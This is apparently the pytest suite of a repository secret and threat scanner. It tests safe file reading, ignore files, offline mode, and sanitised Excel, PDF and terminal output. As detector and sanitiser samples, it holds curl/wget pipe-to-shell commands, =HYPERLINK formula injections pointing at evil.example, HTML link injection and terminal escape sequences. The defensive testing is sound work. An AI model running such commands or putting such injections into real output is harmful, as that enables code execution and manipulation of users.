import hashlib
import json
import os
import re
import socket
import string
import sys
import threading
import time
import zipfile
import zlib
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Tuple
from unittest.mock import MagicMock

import pytest

from threatdeflect.cli.main import _print_repo_summary, cli_log_callback, terminal_text
from threatdeflect.core.repository_analyzer import (
    CONFIG_LINE,
    CREDENTIAL_FILE_PATTERNS,
    IGNORE_FILE_NAME,
    OFFLINE_NOTE,
    RepositoryAnalyzer,
    pipes_download_into_shell,
    read_local_file,
    strip_inline_comment,
)
from threatdeflect.core.report_generator import ReportGenerator

POSIX_ONLY = pytest.mark.skipif(os.name != "posix", reason="links simbólicos exigem POSIX")
BASE62 = string.digits + string.ascii_uppercase + string.ascii_lowercase
OLD_REMOTE_PIPE = re.compile(r"(?i)\b(curl|wget|fetch)\b[^|]*\|\s*(?:sudo\s+)?(sh|bash|zsh|node|python[23]?)\b")
OLD_CONFIG_LINE = re.compile(r"^\s*(?:-\s+)?(?:export\s+)?([A-Za-z_][A-Za-z0-9_.\-]*)\s*[=:]\s*(.+?)\s*$")


def derive(label: str, length: int) -> str:
    output: List[str] = []
    counter = 0
    limit = 256 - (256 % len(BASE62))
    while len(output) < length:
        for byte in hashlib.sha256(f"{label}:{counter}".encode()).digest():
            if byte < limit:
                output.append(BASE62[byte % len(BASE62)])
                if len(output) == length:
                    break
        counter += 1
    return "".join(output)


def github_token(label: str) -> str:
    body = derive(label, 30)
    number = zlib.crc32(body.encode())
    digits = ""
    while number:
        number, remainder = divmod(number, 62)
        digits = BASE62[remainder] + digits
    return f"ghp_{body}{digits.rjust(6, '0')}"


def write_secret(path: Path, label: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(f'GITHUB_TOKEN = "{github_token(label)}"\n', encoding="utf-8")


def scan(root: Path, **options: Any) -> Tuple[Dict[str, Any], Dict[str, Any], MagicMock]:
    client = MagicMock()
    options.setdefault("offline", True)
    results, state = RepositoryAnalyzer(str(root), client, **options).run_analysis()
    return results, state, client


def reported_files(results: Dict[str, Any]) -> List[str]:
    files: List[str] = []
    for finding in results["findings"]:
        files.append(finding.get("file", ""))
        files.extend(location.rsplit(":", 1)[0] for location in finding.get("locations", []))
    return files


def test_read_local_file_returns_regular_file_content(tmp_path: Path) -> None:
    target = tmp_path / "a.py"
    target.write_bytes(b"x = 1\n")
    assert read_local_file(str(target)) == b"x = 1\n"


def test_read_local_file_respects_size_limit(tmp_path: Path) -> None:
    target = tmp_path / "big.py"
    target.write_bytes(b"a" * 11)
    assert read_local_file(str(target), max_size=10) is None
    assert read_local_file(str(target), max_size=11) == b"a" * 11


def test_read_local_file_rejects_directories_and_missing_paths(tmp_path: Path) -> None:
    assert read_local_file(str(tmp_path)) is None
    assert read_local_file(str(tmp_path / "missing.py")) is None


@POSIX_ONLY
def test_read_local_file_never_follows_symlinks(tmp_path: Path) -> None:
    target = tmp_path / "real.py"
    target.write_text("x = 1\n")
    link = tmp_path / "link.py"
    link.symlink_to(target)
    assert read_local_file(str(link)) is None


@pytest.mark.skipif(not hasattr(os, "mkfifo"), reason="sem FIFO nesta plataforma")
def test_read_local_file_does_not_block_on_fifo(tmp_path: Path) -> None:
    fifo = tmp_path / "pipe.py"
    os.mkfifo(fifo)
    outcome: List[Optional[bytes]] = []
    worker = threading.Thread(target=lambda: outcome.append(read_local_file(str(fifo))), daemon=True)
    worker.start()
    worker.join(timeout=5)
    assert not worker.is_alive()
    assert outcome == [None]


@POSIX_ONLY
def test_links_pointing_outside_the_folder_are_not_read(tmp_path: Path) -> None:
    outside = tmp_path / "outside"
    write_secret(outside / "credentials.py", "outside-file")
    write_secret(outside / "nested" / "inner.py", "outside-dir")
    root = tmp_path / "repo"
    write_secret(root / "app" / "settings.py", "inside")
    (root / "link.py").symlink_to(outside / "credentials.py")
    (root / "linked_dir").symlink_to(outside / "nested")
    (root / "zero.py").symlink_to("/dev/zero")
    results, _, _ = scan(root)
    files = reported_files(results)
    assert "app/settings.py" in files
    assert not any(name.startswith(("link.py", "linked_dir", "zero.py")) for name in files)
    assert results["stats"]["files_listed"] == 1


@POSIX_ONLY
def test_ignore_file_behind_a_link_is_not_applied(tmp_path: Path) -> None:
    outside = tmp_path / "outside.ignore"
    outside.write_text("*\nrule:GitHub Token\n")
    root = tmp_path / "repo"
    write_secret(root / "app" / "settings.py", "behind-link")
    (root / IGNORE_FILE_NAME).symlink_to(outside)
    results, _, _ = scan(root)
    assert "app/settings.py" in reported_files(results)


@pytest.mark.skipif(sys.platform != "linux", reason="nomes fora de UTF-8 só existem em Linux")
def test_file_with_non_utf8_name_is_scanned_and_reported(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    root.mkdir()
    raw_name = os.path.join(os.fsencode(root), b"evil\xff.py")
    try:
        with open(raw_name, "wb") as handle:
            handle.write(f'GITHUB_TOKEN = "{github_token("non-utf8")}"\n'.encode())
    except OSError:
        pytest.skip("sistema de arquivos recusa nome fora de UTF-8")
    results, state, _ = scan(root)
    assert "evil\ufffd.py" in reported_files(results)
    json.dumps(state)
    report = tmp_path / "report.xlsx"
    ReportGenerator(repo_results=[results]).generate_excel(str(report))
    assert report.stat().st_size > 0


def test_repo_ignore_file_hides_findings_but_leaves_a_note(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    write_secret(root / "app" / "settings.py", "visible")
    write_secret(root / "payload" / "loader.py", "hidden")
    (root / IGNORE_FILE_NAME).write_text("payload/\n")
    results, _, _ = scan(root)
    files = reported_files(results)
    assert "app/settings.py" in files
    assert "payload/loader.py" not in files
    assert any(IGNORE_FILE_NAME in note and "1 arquivo e 0 achados" in note for note in results["notes"])


def test_paranoid_mode_disregards_repository_exclusion_files(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    (root / ".git").mkdir(parents=True)
    write_secret(root / "app" / "settings.py", "plain")
    write_secret(root / "payload" / "loader.py", "repo-ignored")
    write_secret(root / "build_helper.py", "git-ignored")
    (root / IGNORE_FILE_NAME).write_text("payload/\nrule:GitHub Token\n")
    (root / ".gitignore").write_text("build_helper.py\n")

    default_results, _, _ = scan(root)
    assert reported_files(default_results) == []
    notes = " | ".join(default_results["notes"])
    assert "1 arquivo e 1 achado" in notes
    assert "1 arquivo ficou fora da análise" in notes

    paranoid_results, _, _ = scan(root, include_low_confidence=True)
    assert {"app/settings.py", "payload/loader.py", "build_helper.py"} <= set(reported_files(paranoid_results))
    assert any("desconsiderado" in note for note in paranoid_results["notes"])


def test_cache_never_carries_hidden_files_across_modes(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    write_secret(root / "payload" / "loader.py", "cached-hidden")
    (root / IGNORE_FILE_NAME).write_text("payload/\n")

    first, first_state, _ = scan(root)
    assert reported_files(first) == []

    second, second_state, _ = scan(root, cached_data=first_state, include_low_confidence=True)
    assert "payload/loader.py" in reported_files(second)

    third, _, _ = scan(root, cached_data=second_state)
    assert reported_files(third) == []
    assert any("1 arquivo" in note for note in third["notes"])


def test_hidden_findings_note_survives_the_cache(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    write_secret(root / "app" / "settings.py", "rule-hidden")
    (root / IGNORE_FILE_NAME).write_text("rule:GitHub Token\n")
    first, state, _ = scan(root)
    second, _, _ = scan(root, cached_data=json.loads(json.dumps(state)))
    assert second["stats"]["files_cached"] >= 1
    for results in (first, second):
        assert reported_files(results) == []
        assert any("0 arquivos e 1 achado" in note for note in results["notes"])


def test_huge_repo_ignore_file_is_capped(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    write_secret(root / "app" / "settings.py", "capped")
    (root / IGNORE_FILE_NAME).write_text("".join(f"nothing_{index}/\n" for index in range(5000)))
    started = time.perf_counter()
    results, _, _ = scan(root)
    assert time.perf_counter() - started < 10
    assert "app/settings.py" in reported_files(results)
    assert any("200 primeiros" in note for note in results["notes"])


def test_offline_mode_sends_nothing_to_external_services(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    root.mkdir()
    (root / "package.json").write_text(json.dumps({"dependencies": {"left-pad": "1.3.0"}}))
    (root / "app.js").write_text('fetch("https://downloads.example.org/payload.js")\n')
    results, _, client = scan(root, offline=True)
    client.check_package_vulnerability.assert_not_called()
    client.check_url.assert_not_called()
    client.check_url_urlhaus.assert_not_called()
    assert OFFLINE_NOTE in results["notes"]
    assert results["dependencies"]


def test_online_mode_still_checks_dependencies_and_urls(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    root.mkdir()
    (root / "package.json").write_text(json.dumps({"dependencies": {"left-pad": "1.3.0"}}))
    (root / "app.js").write_text('const loader = "https://cdn.payload-host.net/stage2.js";\n')
    client = MagicMock()
    client.check_package_vulnerability.return_value = []
    client.check_url.return_value = {}
    client.check_url_urlhaus.return_value = {}
    client.get_local_models.return_value = ["Erro: Endpoint não configurado"]
    results, _ = RepositoryAnalyzer(str(root), client).run_analysis()
    client.check_package_vulnerability.assert_called()
    client.check_url.assert_called()
    client.check_url_urlhaus.assert_called()
    assert OFFLINE_NOTE not in results["notes"]


PIPE_SAMPLES = [
    "curl -fsSL https://x.sh | sh", "wget -qO- https://x | sudo bash", "curl x || sh", "curl x | grep y | sh",
    "curl x |   python3 -", "echo curl | sh", "fetch https://x|node", "curlx | sh", "curl x | shell",
    "node build.js", "CURL X | BASH", "a | curl x | zsh", "curl x |\tsudo  sh", "", "|", "curl|sh",
]


@pytest.mark.parametrize("command", PIPE_SAMPLES)
def test_pipe_detection_matches_previous_behaviour(command: str) -> None:
    assert pipes_download_into_shell(command) == bool(OLD_REMOTE_PIPE.search(command))


CONFIG_SAMPLES = [
    "API_KEY=abc123", "export TOKEN = 'xyz'  # comment", "password: hunter2 #x", "- secret: value", "KEY=   ",
    "KEY=", "KEY=a#b", "KEY=#b c", "KEY= v1 # c1 # c2", "db.password = p@ss word  ", "TOKEN=\t\tvalue\t", "a=b",
    "  spaced_key  :  'quoted value'  ", "KEY=val\u00a0#nbsp", "no assignment here", "export API_TOKEN=\"q w\" #c",
]


@pytest.mark.parametrize("line", CONFIG_SAMPLES)
def test_config_value_extraction_matches_previous_behaviour(line: str) -> None:
    old, new = OLD_CONFIG_LINE.match(line), CONFIG_LINE.match(line)
    assert bool(old) == bool(new)
    if old and new:
        assert old.group(1) == new.group(1)
        old_value = re.split(r"\s+#", old.group(2), maxsplit=1)[0].strip().strip("'\"")
        new_value = strip_inline_comment(new.group(2)).strip().strip("'\"")
        assert old_value == new_value


def test_git_credentials_pattern_still_finds_stored_tokens() -> None:
    pattern = CREDENTIAL_FILE_PATTERNS[".git-credentials"]
    content = "https://user:tok3n-value@github.com\nhttps://other:s3cr3t%40x@gitlab.com\n"
    assert [match.group(1) for match in pattern.finditer(content)] == ["tok3n-value", "s3cr3t%40x"]


ADVERSARIAL_INPUTS: List[Callable[[], Any]] = [
    lambda: pipes_download_into_shell("curl " * 200_000),
    lambda: CONFIG_LINE.match("A=x" + " " * 1_000_000 + "y"),
    lambda: strip_inline_comment("x" + " " * 1_000_000 + "y"),
    lambda: list(CREDENTIAL_FILE_PATTERNS[".git-credentials"].finditer("http://a:" * 110_000)),
]


@pytest.mark.parametrize("payload", ADVERSARIAL_INPUTS)
def test_adversarial_inputs_finish_quickly(payload: Callable[[], Any]) -> None:
    started = time.perf_counter()
    payload()
    assert time.perf_counter() - started < 2.0


def test_hostile_env_file_does_not_stall_the_scan(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    root.mkdir()
    (root / ".env").write_text("SECRET_KEY=x" + " " * 900_000 + "y\n")
    started = time.perf_counter()
    scan(root)
    assert time.perf_counter() - started < 10


def hostile_repo_result(tmp_path: Path) -> Dict[str, Any]:
    return {
        "url": str(tmp_path / "repo"), "risk_score": 90, "notes": ["=1+1"], "dependencies": {}, "review": [],
        "stats": {},
        "extracted_iocs": [{"ioc": "http://evil.example/x", "source_file": '=HYPERLINK("http://evil.example","x")'}],
        "findings": [{
            "severity": "HIGH", "type": "Secret", "file": "=1+2.py", "line": 1, "confidence": 0.9,
            "description": '=HYPERLINK("http://evil.example","clique")',
            "evidence": "external:C:\\Windows\\System32\\calc.exe",
        }],
    }


def test_excel_report_never_turns_repository_text_into_formulas_or_links(tmp_path: Path) -> None:
    report = tmp_path / "r.xlsx"
    ReportGenerator(repo_results=[hostile_repo_result(tmp_path)]).generate_excel(str(report))
    with zipfile.ZipFile(report) as archive:
        names = archive.namelist()
        sheets = [archive.read(name).decode("utf-8") for name in names if name.startswith("xl/worksheets/sheet")]
        rels = [archive.read(name).decode("utf-8") for name in names if name.startswith("xl/worksheets/_rels/")]
        shared = archive.read("xl/sharedStrings.xml").decode("utf-8")
    assert sheets
    assert not any("<f>" in sheet for sheet in sheets)
    assert not any("evil.example" in rel or "calc.exe" in rel for rel in rels)
    assert "=1+2.py" in shared


def test_excel_report_keeps_lookup_links_clickable(tmp_path: Path) -> None:
    report = tmp_path / "ips.xlsx"
    ReportGenerator(ip_results={"8.8.8.8": {}}).generate_excel(str(report))
    with zipfile.ZipFile(report) as archive:
        rels = " ".join(
            archive.read(name).decode("utf-8") for name in archive.namelist() if name.startswith("xl/worksheets/_rels/")
        )
    assert "https://www.virustotal.com/gui/ip-address/8.8.8.8" in rels
    assert "https://www.abuseipdb.com/check/8.8.8.8" in rels


HOSTILE_SUMMARY = (
    '## Resumo <img src="http://127.0.0.1:9/x.png"/>\n'
    '- **Ponto** <font color="red">x</font> & <b>\n'
    "| a | b |\n|---|---|\n| linha<br>quebrada | HIGH |\n"
    "Texto com <a href=\"http://evil.example\">link</a>"
)


def test_pdf_summary_shows_ai_markup_as_plain_text(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    attempts: List[Any] = []
    monkeypatch.setattr(socket, "create_connection", lambda *a, **k: attempts.append(a) or (_ for _ in ()).throw(OSError("blocked")))
    generator = ReportGenerator()
    _, _, styles = generator._setup_pdf_styles()
    story = generator._build_ai_summary_story(HOSTILE_SUMMARY, styles)
    texts = " ".join(item.getPlainText() for item in story if hasattr(item, "getPlainText"))
    assert '<img src="http://127.0.0.1:9/x.png"/>' in texts
    assert '<font color="red">' in texts
    assert '<a href="http://evil.example">' in texts
    report = tmp_path / "r.pdf"
    generator.generate_pdf_summary(str(report), HOSTILE_SUMMARY)
    assert report.stat().st_size > 0
    assert attempts == []


def test_terminal_text_neutralizes_control_and_bidi_characters() -> None:
    hostile = "a\x1b]52;c;Y3VybCBldmlsfHNo\x1b\\b\x1b[2J\u202eexe.py\r\nfim\x07"
    cleaned = terminal_text(hostile)
    for forbidden in ("\x1b", "\u202e", "\r", "\n", "\x07"):
        assert forbidden not in cleaned
    assert "\\u001b" in cleaned
    assert "\n" in terminal_text("linha1\nlinha2", keep_newlines=True)


def test_cli_output_survives_hostile_names(capsys: pytest.CaptureFixture[str]) -> None:
    cli_log_callback("Iniciando: projeto[/bold]\x1b[2J")
    _print_repo_summary({"repositories": [{
        "findings": [{"severity": "HIGH", "type": "X[/x]", "file": "a\x1b]52;c;eA==\x07.py", "line": 3, "evidence": "[/bold]"}],
        "review": [], "notes": ["nota [/x] \x1b[2J"],
    }]})
    output = capsys.readouterr().out
    assert "\x1b]52" not in output
    assert "\x1b[2J" not in output
    assert "nota [/x]" in output
